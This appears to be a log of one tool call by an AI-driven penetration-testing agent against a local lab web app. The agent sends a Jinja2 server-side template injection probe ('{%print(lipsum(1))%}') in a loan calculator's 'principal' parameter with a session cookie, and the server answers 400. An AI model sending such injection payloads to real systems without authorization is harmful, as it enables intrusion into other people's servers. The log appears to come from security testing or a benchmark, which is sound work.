# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-23
- **Identifier**: include_login_test
- **Call ID**: 3JDdWKEjZUpDvJ1o9XJkOwb2LzZ

## Parameters

Parameter generation took **20.16s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "include_login_test",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "query-params": "principal={%print(lipsum(1))%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "no",
    "method": "GET",
    "keyword": "loan_principal",
    "timeout": 10,
    "redirect-times": 3,
    "show-request": "no"
  }
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: "no"
keyword: loan_principal
method: GET
query-params: principal={%print(lipsum(1))%}&payment=212.47&term=60
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (330 bytes):
GET /total_loan_payments?principal=%7B%25print%28lipsum%281%29%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 747ns, connect: 433.243µs, server: 9.704588ms, total: 11.391076ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 48)
[info] response packet [size:302] saved to /home/djx/yakit-projects/temp/http-response-1661952074.txt
[info] response packet (302 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 07:53:48 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Type: text/html; charset=utf-8
  10 | Content-Length: 48
  11 | 
  12 > Computed `loan_principal` value is not a number.
                  ^~~~~~~~~~~~~~~                      

``````````

## STDERR

(empty)
